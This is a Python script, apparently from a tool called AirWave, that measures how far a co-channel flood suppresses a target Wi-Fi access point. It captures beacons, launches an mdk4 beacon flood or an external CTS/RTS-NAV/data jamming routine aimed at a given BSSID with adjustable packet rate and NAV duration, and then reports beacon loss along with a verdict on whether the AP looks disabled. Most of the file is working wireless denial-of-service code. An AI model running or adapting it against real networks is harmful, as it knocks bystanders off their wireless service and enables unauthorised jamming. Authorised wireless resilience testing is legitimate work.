#!/usr/bin/env python3
"""AirWave 同信道压制评估 helper。

在目标信道先捕获基线 Beacon，再用 mdk4 做 Beacon Flood，压制期间继续
捕获，最后捕获恢复段。比较目标 AP 的 Beacon 速率，判断 AP 是否仍在
空口发信标。单射频不能同时独立收发，因此这里只做“AP Beacon 存活”
评估，不代表客户端业务一定可用；客户端 Ping/吞吐需要第二台 STA。
"""
import argparse
import json
import os
import re
import struct
import subprocess
import sys
import tempfile
import time
from collections import Counter



def run(cmd, timeout=15, **kwargs):
    return subprocess.run(cmd, capture_output=True, text=True, timeout=timeout, **kwargs)


def set_channel(iface, channel):
    # MT7612U 在 no-HT 的 20MHz 监听模式下收不到 Beacon；必须显式 HT20。
    r = run(["iw", "dev", iface, "set", "channel", str(channel), "HT20"], timeout=8)
    if r.returncode != 0:
        r = run(["iw", "dev", iface, "set", "channel", str(channel)], timeout=8)
    return r.returncode == 0, (r.stderr or r.stdout or "").strip()


def capture(iface, seconds, path):
    """Capture all Beacons on the current channel; terminate tcpdump directly."""
    try:
        os.remove(path)
    except Exception:
        pass
    proc = subprocess.Popen(["tcpdump", "-i", iface, "-s", "0", "-w", path,
                             "wlan type mgt subtype beacon"],
                            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    time.sleep(max(1, int(seconds)))
    proc.terminate()
    try:
        proc.wait(timeout=3)
    except Exception:
        proc.kill()
    return True, ""


def parse_beacons(path, target_bssid=""):
    """Fast pcap reader: radiotap + 802.11 Beacon header + SSID IE.

    不依赖 Scapy：Scapy 解析 5k 包要 30 秒，评估任务会被拖慢一个数量级。
    """
    if not os.path.exists(path) or os.path.getsize(path) < 24:
        return {"total": 0, "unique_bssids": 0, "target": 0, "ssids": []}
    total = 0
    target = 0
    bssids = set()
    ssids = []
    with open(path, "rb") as f:
        data = f.read()
    magic = data[:4]
    if magic == b"\xd4\xc3\xb2\xa1":
        endian = "<"
    elif magic == b"\xa1\xb2\xc3\xd4":
        endian = ">"
    else:
        return {"total": 0, "unique_bssids": 0, "target": 0, "ssids": []}
    linktype = struct.unpack_from(endian + "I", data, 20)[0]
    pos = 24
    while pos + 16 <= len(data):
        incl_len = struct.unpack_from(endian + "I", data, pos + 8)[0]
        pos += 16
        pkt = data[pos:pos + incl_len]
        pos += incl_len
        off = 0
        if linktype == 127 and len(pkt) >= 4:
            radiotap_len = struct.unpack_from("<H", pkt, 2)[0]
            if radiotap_len < 8 or radiotap_len > len(pkt):
                continue
            off = radiotap_len
        if len(pkt) < off + 24:
            continue
        fc = struct.unpack_from("<H", pkt, off)[0]
        if (fc & 0x0c) != 0x00 or (fc & 0xf0) != 0x80:
            continue
        bssid = pkt[off + 16:off + 22].hex(":")
        if not bssid or bssid == "ff:ff:ff:ff:ff:ff":
            continue
        total += 1
        bssids.add(bssid)
        if target_bssid and bssid == target_bssid.lower():
            target += 1
        p = off + 36
        while p + 2 <= len(pkt):
            eid = pkt[p]
            elen = pkt[p + 1]
            if p + 2 + elen > len(pkt):
                break
            if eid == 0:
                ssids.append(pkt[p + 2:p + 2 + elen].decode("utf-8", "replace")[:32])
                break
            p += 2 + elen
    return {"total": total, "unique_bssids": len(bssids),
            "target": target, "ssids": ssids[:20]}


def summarize(label, path, seconds, target_bssid=""):
    d = parse_beacons(path, target_bssid)
    d["seconds"] = round(float(seconds), 2)
    d["beacon_rate"] = round(d["total"] / max(0.1, float(seconds)), 1)
    d["target_rate"] = round(d["target"] / max(0.1, float(seconds)), 1)
    d["label"] = label
    return d


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--iface", required=True)
    ap.add_argument("--channel", type=int, required=True)
    ap.add_argument("--bssid", default="")
    ap.add_argument("--seconds", type=int, default=20)
    ap.add_argument("--rate", type=int, default=1000)
    ap.add_argument("--ssids", default="")
    ap.add_argument("--fill-mode", type=int, default=1)
    ap.add_argument("--engine", default="data", choices=["cts", "rts", "data", "mdk4"])
    ap.add_argument("--pps", type=int, default=550)
    ap.add_argument("--payload", type=int, default=250)
    ap.add_argument("--duration-us", type=int, default=32767)
    ap.add_argument("--baseline-seconds", type=int, default=5)
    ap.add_argument("--after-seconds", type=int, default=4)
    ap.add_argument("--progress-file", default="")
    args = ap.parse_args()

    started = time.time()
    target = (args.bssid or "").strip().lower()
    result = {
        "ok": False, "iface": args.iface, "channel": args.channel,
        "target_bssid": target, "seconds": args.seconds,
        "baseline": {}, "during": {}, "after": {}, "error": "",
        "verdict": "", "loss_pct": None, "engine": args.engine,
    }
    phase = "starting"

    def write_progress(status="running"):
        if not args.progress_file:
            return
        payload = dict(result)
        payload.update({
            "status": status, "phase": phase,
            "elapsed": round(time.time() - started, 1),
            "progress": min(99, int(time.time() - started) / max(1, args.seconds + args.baseline_seconds + args.after_seconds + 6) * 100),
        })
        try:
            tmp = args.progress_file + ".tmp"
            with open(tmp, "w", encoding="utf-8") as f:
                json.dump(payload, f, ensure_ascii=False)
            os.replace(tmp, args.progress_file)
        except Exception:
            pass

    if not os.path.exists(f"/sys/class/net/{args.iface}"):
        result["error"] = f"接口 {args.iface} 不存在"
        write_progress("error")
        print(json.dumps(result, ensure_ascii=False))
        return 1
    if not target:
        # 没有目标 BSSID 时仍可做“信道占用”评估：统计基线/压制/恢复的
        # 信道内 Beacon 总量和唯一 BSSID 数，只是不判定某个 AP 的存活。
        pass

    ok, msg = set_channel(args.iface, args.channel)
    if not ok:
        result["error"] = f"切换到 CH{args.channel} 失败: {msg}"
        write_progress("error")
        print(json.dumps(result, ensure_ascii=False))
        return 1

    base_path = f"/tmp/airwave_assess_base_{os.getpid()}.pcap"
    during_path = f"/tmp/airwave_assess_during_{os.getpid()}.pcap"
    after_path = f"/tmp/airwave_assess_after_{os.getpid()}.pcap"
    ssid_file = f"/tmp/airwave_assess_ssids_{os.getpid()}.txt"

    # SSID 列表；不足 50 条时补足，避免压制强度过低。
    names = []
    for line in (args.ssids or "").replace("\n", ",").split(","):
        name = line.strip()[:32]
        if name and name not in names:
            names.append(name)
    while len(names) < 50:
        names.append(f"AssessSSID-{len(names) + 1:03d}")
    with open(ssid_file, "w", encoding="utf-8") as f:
        f.write("\n".join(names) + "\n")

    try:
        phase = "baseline"
        write_progress()
        ok, msg = capture(args.iface, args.baseline_seconds, base_path)
        if not ok:
            raise RuntimeError(f"基线抓包失败: {msg}")
        result["baseline"] = summarize("baseline", base_path, args.baseline_seconds, target)
        write_progress()

        phase = "flooding"
        write_progress()
        # 抓包先启动，mdk4 随后切到同一信道并开始 flood。
        cap = subprocess.Popen(
            ["tcpdump", "-i", args.iface, "-s", "0", "-w", during_path,
             "wlan type mgt subtype beacon"],
            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        time.sleep(0.8)
        occ_progress = f"/tmp/airwave_occ_{os.getpid()}.json"
        if args.engine == "mdk4":
            flood_cmd = ["mdk4", args.iface, "b", "-f", ssid_file, "-t", "0",
                         "-w", "a", "-m", "-b", "b" if args.fill_mode else "g",
                         "-c", str(args.channel), "-s", str(max(10, min(1000, args.rate)))]
        else:
            if args.engine == "rts" and not target:
                raise RuntimeError("RTS-NAV 需要目标 AP 的 BSSID")
            occ = os.path.join(os.path.dirname(os.path.abspath(__file__)), "channel_occupancy.py")
            flood_cmd = ["python3", occ, "--iface", args.iface,
                         "--channel", str(args.channel), "--mode", args.engine,
                         "--seconds", str(args.seconds),
                         "--pps", str(max(10, min(1000, args.pps))),
                         "--payload", str(max(1, min(2304, args.payload))),
                         "--duration-us", str(max(1, min(32767, args.duration_us))),
                         "--progress-file", occ_progress]
            if target:
                flood_cmd += ["--target", target]
        flood = subprocess.Popen(flood_cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        time.sleep(max(1, args.seconds))
        if flood.poll() is None:
            flood.terminate()
            try:
                flood.wait(timeout=2)
            except Exception:
                flood.kill()
        if cap.poll() is None:
            cap.terminate()
            try:
                cap.wait(timeout=3)
            except Exception:
                cap.kill()
        if args.engine != "mdk4" and os.path.exists(occ_progress):
            try:
                with open(occ_progress, "r", encoding="utf-8") as f:
                    occ = json.load(f)
                result["occupancy"] = {
                    "sent": occ.get("sent"), "fps": occ.get("fps"),
                    "nav_coverage_pct": occ.get("nav_coverage_pct"),
                    "airtime_pct": occ.get("airtime_pct"),
                    "pps": occ.get("pps"), "duration_us": occ.get("duration_us"),
                    "label": occ.get("label"),
                }
                os.remove(occ_progress)
            except Exception:
                pass
        result["during"] = summarize("during", during_path, args.seconds, target)
        write_progress()

        phase = "after"
        write_progress()
        ok, msg = capture(args.iface, args.after_seconds, after_path)
        if not ok:
            raise RuntimeError(f"恢复段抓包失败: {msg}")
        result["after"] = summarize("after", after_path, args.after_seconds, target)

        base_rate = float(result["baseline"].get("target_rate") or 0)
        during_rate = float(result["during"].get("target_rate") or 0)
        if base_rate > 0:
            result["loss_pct"] = round(max(0.0, (1.0 - during_rate / base_rate) * 100.0), 1)
        if not target:
            result["verdict"] = "未指定目标 AP：仅统计该信道的 Beacon 总量和唯一 BSSID 数"
        elif base_rate <= 0:
            result["verdict"] = "基线没有捕获到目标 AP 的 Beacon，无法判定"
        elif during_rate <= 0:
            result["verdict"] = "压制期间目标 AP 没有 Beacon，疑似已不可用"
        elif result["loss_pct"] >= 50:
            result["verdict"] = "目标 AP Beacon 严重丢失，判定为明显受影响"
        elif result["loss_pct"] >= 20:
            result["verdict"] = "目标 AP Beacon 明显下降，判定为受影响"
        else:
            result["verdict"] = "目标 AP 仍在正常发 Beacon，未判定为不可用"
        result["ssid_count"] = len(names)
        result["fill_mode"] = bool(args.fill_mode)
        result["ok"] = True
        phase = "done"
        write_progress("done")
        print(json.dumps(result, ensure_ascii=False))
        return 0
    except Exception as exc:
        result["error"] = str(exc)[:300]
        phase = "error"
        write_progress("error")
        print(json.dumps(result, ensure_ascii=False))
        return 1
    finally:
        for p in (base_path, during_path, after_path, ssid_file):
            try:
                os.remove(p)
            except Exception:
                pass


if __name__ == "__main__":
    sys.exit(main())
